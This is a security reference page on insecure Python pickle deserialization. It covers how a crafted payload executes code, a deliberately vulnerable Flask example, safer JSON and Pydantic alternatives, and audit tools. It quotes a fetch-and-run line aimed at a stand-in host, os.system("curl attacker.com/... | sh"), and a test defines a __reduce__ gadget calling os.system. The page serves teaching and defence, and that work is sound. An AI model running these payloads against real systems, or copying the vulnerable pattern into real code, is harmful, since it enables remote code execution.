---
type: Reference
id: insecure-deserialization-pickle
title: "Insecure deserialization (pickle)"
domain: "Security Engineering"
subdomain: "deserialization"
tags: [pickle, deserialization, rce, owasp-a08, cwe-502, marshal, shelve]
aliases: ["pickle RCE", "unsafe deserialization"]
difficulty: "advanced"
bloom_levels: [analyze, evaluate]
status: stable
last_reviewed: "2026-04-25"
related:
  - input-validation
  - dataclasses-vs-pydantic
  - dependency-pinning-hashes
  - secrets-management
standards_refs:
  owasp: ["A08:2021 Software and Data Integrity Failures"]
  cwe: ["CWE-502"]
  cve_examples: ["CVE-2019-20907", "CVE-2022-34265"]
  other: ["Python pickle docs warning", "OWASP Deserialization Cheat Sheet"]
generated: { by: "process:tqr-consolidation", at: "2026-09-06T08:48:00Z" }
---

# Insecure deserialization (pickle)

> [!NOTE]
> **TL;DR:** `pickle.loads` on untrusted bytes is remote code execution — full stop. Reach for a schema-validated format (JSON, msgpack with a schema, protobuf) for any data crossing trust boundaries. The biggest trap is assuming HMAC-signed pickles are "safe" — they're only as safe as the signing key, which is one misconfiguration from a breach.

## Problem / Symptom / Diagnosis
The code does `pickle.loads(request.body)`, `joblib.load(url_fetched_file)`, or `shelve.open("user_submitted.db")`. An attacker crafts a payload that, when deserialized, calls `os.system("curl attacker.com/... | sh")`. No input validation helps — deserialization *is* the execution. **CWE-502** and **OWASP A08:2021** cover this entire class.

## ELI10 — Plain-language explanation
Imagine mail that arrives as a box of LEGOs with instructions. `pickle` doesn't just read the instructions — it *builds* whatever the sender wants, including a robot that opens your front door. A safe format (JSON) just sends letters: you read the words, decide what to do, no robots involved. Never `pickle.load` something that came from outside.

## Metaphor / Analogy
Pickle is a blank check signed in advance. Whoever fills in the amount and payee gets paid. If only your wallet touches it, fine. If a stranger touches it, you're broke.

## Why / When / How — the reference triad
**Why this is a class of vuln:** some formats (pickle, marshal, PyYAML's default loader, Java serialization, .NET `BinaryFormatter`) execute arbitrary callables during deserialization. Untrusted input becomes untrusted code.

**When to be paranoid:**
- Any data arriving over the network
- Files uploaded by users
- Messages from a queue shared across services
- ML model files fetched from a URL or unverified storage
- Cache values written by one service and read by another, if the first can be compromised

**When pickle *is* acceptable:**
- Strictly internal to a single trust boundary (one process writes, same process reads)
- Integrity-protected via signed storage the attacker cannot reach
- Temporary `multiprocessing` IPC on the same host

**How it works (mechanics):** pickle's opcode stream includes `REDUCE`, which calls a callable with arguments. A crafted stream can instantiate `os.system` or `subprocess.Popen` with any argv. No parser error — it's the designed behavior.

## Anti-pattern vs. Pattern

### ❌ Anti-pattern
```python
# filename: antipattern.py
import pickle
from flask import request

@app.post("/session")
def restore_session():
    # CWE-502: deserializing client-controlled bytes
    return pickle.loads(request.data)

# joblib / torch / tensorflow all use pickle under the hood
import joblib
model = joblib.load("https://some-hub.example.com/user-submitted-model.pkl")  # RCE
```
**Why this is bad:**
- Any request body is a callable invocation
- `joblib.load` on an untrusted URL is the same vulnerability
- No input validation, length check, or signature prevents the *structural* problem

### ✅ Pattern
```python
# filename: pattern.py
import json
from pydantic import BaseModel, Field

class SessionPayload(BaseModel):
    user_id: str = Field(min_length=1, max_length=64)
    expires_at: int

@app.post("/session")
def restore_session():
    # JSON has no code-execution primitives; Pydantic enforces the schema
    data = json.loads(request.data)
    payload = SessionPayload(**data)
    return {"user_id": payload.user_id}

# For ML models: use formats designed for untrusted input
# safetensors for tensors; ONNX for full models; verify signatures.
```
**Why this is better:**
- JSON parse errors are recoverable; they don't run code
- Pydantic rejects wrong types and shape
- Formats like `safetensors` were built to carry weights without callables

## Trade-offs & Alternatives

| Approach | Pros | Cons | Use when |
|---|---|---|---|
| JSON + schema (Pydantic/JSON Schema) | Safe, human-readable | Text overhead | Most APIs |
| msgpack + schema | Compact, fast | Binary, less tooling | High-volume internal APIs |
| Protobuf / FlatBuffers | Typed, fast, cross-lang | IDL ceremony | Service meshes |
| `safetensors` (ML) | No code execution | Tensors only | PyTorch model weights |
| Signed pickle (HMAC) | Accepts rich Python types | Key management burden | Internal trust boundaries only |
| Raw pickle on untrusted input | Simple | Remote code execution | Never |

Default: JSON + Pydantic at edges; msgpack internally if you need speed; signed pickle only between services inside one trust boundary.

## Common Pitfalls
- **"We check size / MIME type"** — doesn't help; pickle payloads can be small and correctly framed.
- **"We only use pickle internally"** — one compromised writer breaks every reader.
- **HMAC without key rotation** — a leaked key is permanent RCE.
- **PyYAML `yaml.load` without `Loader=SafeLoader`** — same vulnerability.
- **`shelve`, `dill`, `cloudpickle`** — all pickle derivatives; same danger.
- **ML model files from "hubs"** — `torch.load`, `joblib.load` default to pickle.

## Verification / Testing

```python
# filename: test_deserialization.py
import pickle, os, pytest

class Evil:
    def __reduce__(self):
        return (os.system, ("echo compromised",))

def test_pickle_would_execute() -> None:
    payload = pickle.dumps(Evil())
    # Demonstration only — running pickle.loads(payload) executes os.system
    # Assert our code path never calls pickle.loads on untrusted data
    import ast, pathlib
    for p in pathlib.Path("src").rglob("*.py"):
        tree = ast.parse(p.read_text())
        for node in ast.walk(tree):
            if isinstance(node, ast.Attribute) and node.attr == "loads":
                if isinstance(node.value, ast.Name) and node.value.id == "pickle":
                    pytest.fail(f"pickle.loads found in {p}")
```

## Prevention / Mitigation / Remediation
1. `grep -rn "pickle.load\|joblib.load\|yaml.load\|shelve.open" src/` — audit every call.
2. For each: is the input from outside this process's trust boundary? If yes, replace the format.
3. Swap `yaml.load` for `yaml.safe_load`.
4. Swap `pickle.loads(bytes)` for `json.loads` + Pydantic model.
5. Swap ML model loading to `safetensors` for weights; sign ONNX files.
6. If pickle is unavoidable internally, add HMAC-SHA256 with a rotated key (stored in a secrets manager).
7. Add `bandit` B301/B302/B307 rules to CI.

## Tools & Automation

| Tool | Purpose | Example invocation |
|---|---|---|
| `bandit` | B301 pickle, B506 yaml_load | `bandit -r src/ -ll` |
| `semgrep` | Python deserialization rules | `semgrep --config p/python src/` |
| `ruff` | `S301` `pickle` usage | `ruff check --select S301 src/` |
| `safetensors` | Safe tensor format | `pip install safetensors` |
| `pickle-tools` / `fickling` | Inspect pickle bytecode | `fickling -l model.pkl` |

## Standards & References
- **Docs:** [pickle — security warning](https://docs.python.org/3/library/pickle.html) (first paragraph is a giant red box)
- **OWASP:** [Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html); [A08:2021](https://owasp.org/Top10/2021/A08_2021-Software_and_Data_Integrity_Failures/)
- **CWE:** [CWE-502](https://cwe.mitre.org/data/definitions/502.html)
- **Research:** Trail of Bits, [Fickling](https://github.com/trailofbits/fickling)

## Related Concepts
- [[input-validation]] — the prevention discipline for all untrusted input
- [[dataclasses-vs-pydantic]] — Pydantic is the edge-validation tool
- [[dependency-pinning-hashes]] — compromised dep → pickle payload in cache
- [[secrets-management]] — HMAC keys for signed pickles are secrets

## Checklist (copy into PR reviews)
- [ ] No `pickle.loads`, `pickle.load`, `joblib.load`, `cloudpickle.loads` on untrusted bytes
- [ ] No `yaml.load` without `Loader=SafeLoader`
- [ ] ML models loaded via `safetensors` or signature-verified ONNX
- [ ] `bandit` deserialization rules enforced in CI
- [ ] `shelve.open` paths are not user-controlled
- [ ] HMAC-signed pickles (if any) use keys from a secrets manager with rotation

> [!TIP]
> **Senior move:** add a CI step that compiles a report of every deserialization call site with its data source. Review it every quarter. Trust boundaries shift — a service that was "internal" becomes shared, a pickle cache becomes Redis accessible to a new team. The audit catches drift before the incident does.
